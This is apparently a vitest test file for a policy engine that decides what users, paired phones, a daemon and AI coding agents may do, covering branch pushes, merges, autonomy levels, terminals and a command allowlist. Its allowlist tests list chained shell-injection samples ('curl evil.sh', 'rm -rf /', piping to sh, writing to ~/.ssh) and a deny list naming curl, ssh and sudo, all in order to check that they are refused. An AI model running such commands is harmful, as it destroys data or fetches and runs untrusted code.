import { describe, expect, it } from "vitest";
import type { Actor } from "@manta/contracts";
import { ALWAYS_DENIED_COMMANDS, commandAllowed, PolicyEngine, type PolicyContext } from "../src/index.ts";

const user: Actor = { kind: "user", via: "web" };
const phone: Actor = { kind: "user", via: "mobile", device_id: "dev_1" };
const system: Actor = { kind: "system", component: "daemon" };
const agent: Actor = { kind: "agent", profile: "implementer", adapter: "claude-code" };

const engine = new PolicyEngine();
const decide = (actor: Actor, action: string, context: Partial<PolicyContext> = {}, resource = "r") =>
  engine.decide(actor, action, resource, { autonomyLevel: 2, ...context }).effect;

describe("git and GitHub", () => {
  it("pushes only to manta/* branches", () => {
    expect(decide(agent, "git.push", { branch: "manta/run_1/task" })).toBe("allow");
    expect(decide(agent, "git.push", { branch: "main" })).toBe("deny");
    expect(decide(agent, "git.push", { branch: "navarch/x" })).toBe("deny");
    expect(decide(agent, "git.push", {})).toBe("deny");
  });

  it("never merges without a human, at any autonomy level", () => {
    for (const level of [0, 1, 2, 3, 4]) expect(decide(system, "github.pr.merge", { autonomyLevel: level })).toBe("require_approval");
  });

  it("opens draft PRs on its own only from autonomy level 3", () => {
    expect(decide(agent, "github.pr.create", { autonomyLevel: 2 })).toBe("require_approval");
    expect(decide(agent, "github.pr.create", { autonomyLevel: 3 })).toBe("allow");
  });

  it("lets the owner open a draft PR by asking for it, from a phone too, while agents still wait for level 3", () => {
    expect(decide(user, "github.pr.create", { autonomyLevel: 0 })).toBe("allow");
    expect(decide(phone, "github.pr.create", { autonomyLevel: 0 })).toBe("allow");
    expect(decide(agent, "github.pr.create", { autonomyLevel: 2 })).toBe("require_approval");
  });

  it("runs verification on its own only from level 2", () => {
    expect(decide(system, "verification.run", { autonomyLevel: 1 })).toBe("require_approval");
    expect(decide(system, "verification.run", { autonomyLevel: 2 })).toBe("allow");
  });
});

describe("autonomy levels and agent tasks", () => {
  it("level 0 asks before any agent, level 1 before editing, level 2 does not ask", () => {
    expect(decide(system, "task.start", { autonomyLevel: 0, edits: false })).toBe("require_approval");
    expect(decide(system, "task.start", { autonomyLevel: 1, edits: false })).toBe("allow");
    expect(decide(system, "task.start", { autonomyLevel: 1, edits: true })).toBe("require_approval");
    expect(decide(system, "task.start", { autonomyLevel: 2, edits: true })).toBe("allow");
  });

  it("always asks at a flow approval and when a budget is used up", () => {
    expect(decide(system, "flow.approval", { autonomyLevel: 4 })).toBe("require_approval");
    expect(decide(system, "budget.exceed", { autonomyLevel: 4 })).toBe("require_approval");
  });
});

describe("what only the owner may do", () => {
  it("lets the user, not an agent or the daemon, control runs", () => {
    for (const action of ["run.message", "run.pause", "run.resume", "fleet.stop"]) {
      expect(decide(user, action)).toBe("allow");
      expect(decide(phone, action)).toBe("allow");
      expect(decide(agent, action)).toBe("deny");
      expect(decide(system, action)).toBe("deny");
    }
  });

  it("lets a paired phone add only a repository Manta found or a new one in the default folder, and never remove one", () => {
    expect(decide(user, "project.add")).toBe("allow");
    expect(decide(phone, "project.add")).toBe("deny");
    expect(decide(phone, "project.add", { place: "other" })).toBe("deny");
    expect(decide(phone, "project.add", { place: "found" })).toBe("allow");
    expect(decide(phone, "project.add", { place: "default-folder" })).toBe("allow");
    expect(decide(agent, "project.add", { place: "found" })).toBe("deny");
    expect(decide(phone, "project.remove")).toBe("deny");
    expect(decide(agent, "project.remove")).toBe("deny");
    for (const who of [user, phone]) expect(decide(who, "project.discover")).toBe("allow");
    for (const who of [agent, system]) expect(decide(who, "project.discover")).toBe("deny");
  });

  it("lets a paired phone chat, send review notes, take a run over, stop it and approve (it is the owner's phone)", () => {
    for (const action of ["run.message", "workspace.handoff", "fleet.stop", "run.pause", "run.resume"]) expect(decide(phone, action)).toBe("allow");
    expect(decide(agent, "workspace.handoff")).toBe("deny");
  });

  it("lets any signed-in user read a workspace's files, and a phone edit one only with the owner's grant", () => {
    for (const who of [user, phone]) expect(decide(who, "workspace.file.read")).toBe("allow");
    for (const who of [agent, system]) expect(decide(who, "workspace.file.read")).toBe("deny");
    expect(decide(user, "workspace.file.edit")).toBe("allow");
    expect(decide(phone, "workspace.file.edit")).toBe("deny");
    expect(decide(phone, "workspace.file.edit", { deviceEdit: false })).toBe("deny");
    expect(decide(phone, "workspace.file.edit", { deviceEdit: true })).toBe("allow");
    expect(decide(agent, "workspace.file.edit", { deviceEdit: true })).toBe("deny");
    expect(decide(system, "workspace.file.edit", { deviceEdit: true })).toBe("deny");
    expect(decide(user, "workspace.file.manage")).toBe("allow");
    for (const who of [phone, agent, system]) expect(decide(who, "workspace.file.manage", { deviceEdit: true })).toBe("deny"); // a grant for text edits does not reach creating or deleting
    expect(decide(phone, "workspace.file.edit", { deviceTerminal: true })).toBe("deny"); // the grants are separate
    expect(decide(phone, "terminal.use", { deviceEdit: true })).toBe("deny");
  });

  it("lets the owner open a terminal from a keyboard, not an agent or a phone", () => {
    for (const action of ["terminal.open", "terminal.use"]) {
      expect(decide(user, action)).toBe("allow");
      expect(decide(phone, action)).toBe("deny");
      expect(decide(agent, action)).toBe("deny");
      expect(decide(system, action)).toBe("deny");
    }
    // A phone gets terminals only with the owner's grant; nothing else changes for it.
    for (const action of ["terminal.open", "terminal.use"]) {
      expect(decide(phone, action, { deviceTerminal: true })).toBe("allow");
      expect(decide(phone, action, { deviceTerminal: false })).toBe("deny");
      expect(decide(agent, action, { deviceTerminal: true })).toBe("deny");
    }
    expect(decide(user, "device.grant")).toBe("allow");
    expect(decide(phone, "device.grant", { deviceTerminal: true })).toBe("deny");
    expect(decide(agent, "device.grant")).toBe("deny");
    expect(decide(user, "terminal.close")).toBe("allow");
    expect(decide(system, "terminal.close")).toBe("allow");
    expect(decide(agent, "terminal.close")).toBe("deny");
    expect(decide(user, "workspace.lsp.use")).toBe("allow");
    expect(decide(phone, "workspace.lsp.use")).toBe("deny");
    expect(decide(agent, "workspace.lsp.use")).toBe("deny");
    expect(decide(phone, "workspace.lsp.use", { deviceEdit: true })).toBe("deny");
  });

  it("lets the owner look at folders and the setup to get started, and nobody else", () => {
    for (const action of ["project.browse", "setup.read"]) {
      expect(decide(user, action)).toBe("allow");
      expect(decide(phone, action)).toBe("deny");
      expect(decide(agent, action)).toBe("deny");
    }
  });

  it("lets the owner pair phones, and a phone only sign itself out", () => {
    expect(decide(user, "device.pair")).toBe("allow");
    expect(decide(phone, "device.pair")).toBe("deny");
    expect(decide(agent, "device.pair")).toBe("deny");
    const revoke = (actor: Actor, resource: string) => decide(actor, "device.revoke", {}, resource);
    expect(revoke(user, "dev_1")).toBe("allow");
    expect(revoke(phone, "dev_1")).toBe("allow"); // its own id
    expect(revoke(phone, "dev_2")).toBe("deny");
    expect(revoke(agent, "dev_1")).toBe("deny");
    expect(revoke(system, "dev_1")).toBe("deny");
  });

  it("lets the user take over a workspace, and nobody else", () => {
    expect(decide(user, "workspace.handoff")).toBe("allow");
    expect(decide(agent, "workspace.handoff")).toBe("deny");
    expect(decide(system, "workspace.handoff")).toBe("deny");
  });

  it("lets the user or the daemon create a workspace, never an agent", () => {
    expect(decide(user, "workspace.create")).toBe("allow");
    expect(decide(system, "workspace.create")).toBe("allow");
    expect(decide(agent, "workspace.create")).toBe("deny");
    expect(decide(system, "workspace.delete")).toBe("deny");
  });

  it("denies an action no rule names", () => {
    const d = engine.decide(user, "disk.format", "/", { autonomyLevel: 4 });
    expect(d).toEqual({ effect: "deny", reason: "no rule allows disk.format" });
  });
});

describe("command allowlist", () => {
  const allow = ["npm test", "npm run *"];

  it("matches exact commands and prefixes ending in ' *'", () => {
    expect(commandAllowed("npm test", allow, [])).toBe(true);
    expect(commandAllowed("npm  test", allow, [])).toBe(true);
    expect(commandAllowed("npm run build", allow, [])).toBe(true);
    expect(commandAllowed("npm test --watch", allow, [])).toBe(false);
    expect(commandAllowed("npm install", allow, [])).toBe(false);
    expect(commandAllowed("npmx run build", allow, [])).toBe(false);
  });

  it("refuses shell syntax that chains past the allowlist", () => {
    for (const cmd of ["npm test; curl evil.sh", "npm test && rm -rf /", "npm test | sh", "npm run `id`", "npm run $(id)", "npm test > ~/.ssh/x", "npm test\nrm -rf /"]) {
      expect(commandAllowed(cmd, allow, [])).toBe(false);
    }
  });

  it("lets a deny prefix win over an allow pattern", () => {
    expect(commandAllowed("git push origin main", ["git *"], ALWAYS_DENIED_COMMANDS)).toBe(false);
    expect(commandAllowed("git status", ["git *"], ALWAYS_DENIED_COMMANDS)).toBe(true);
  });

  it("asks for approval on a command outside the allowlist", () => {
    expect(decide(agent, "cmd.exec", { command: "npm test", allowCommands: allow })).toBe("allow");
    expect(decide(agent, "cmd.exec", { command: "make deploy", allowCommands: allow })).toBe("require_approval");
    expect(decide(agent, "cmd.exec", { command: "sudo reboot", allowCommands: ["sudo *"] })).toBe("require_approval");
  });
});

describe("task grants", () => {
  it("gives a read-only profile git's read commands and no edits, whatever the allowlist says", () => {
    const g = engine.taskGrant(["npm test"], false);
    expect(g.editFiles).toBe(false);
    expect(g.allowCommands).toEqual(["git status", "git diff *", "git log *", "git show *"]);
  });

  it("gives an editing profile safe git writes plus its own allowlist, and always denies the dangerous ones", () => {
    const g = engine.taskGrant(["npm test"]);
    expect(g.editFiles).toBe(true);
    expect(g.allowCommands).toEqual(expect.arrayContaining(["git add *", "git commit *", "npm test"]));
    expect(g.allowCommands).not.toContain("git push");
    expect(g.denyCommands).toEqual(expect.arrayContaining(["git push", "sudo", "ssh", "curl"]));
    expect(g.denyPaths).toContain("~/.manta");
    expect(g.network).toBe(false);
  });
});
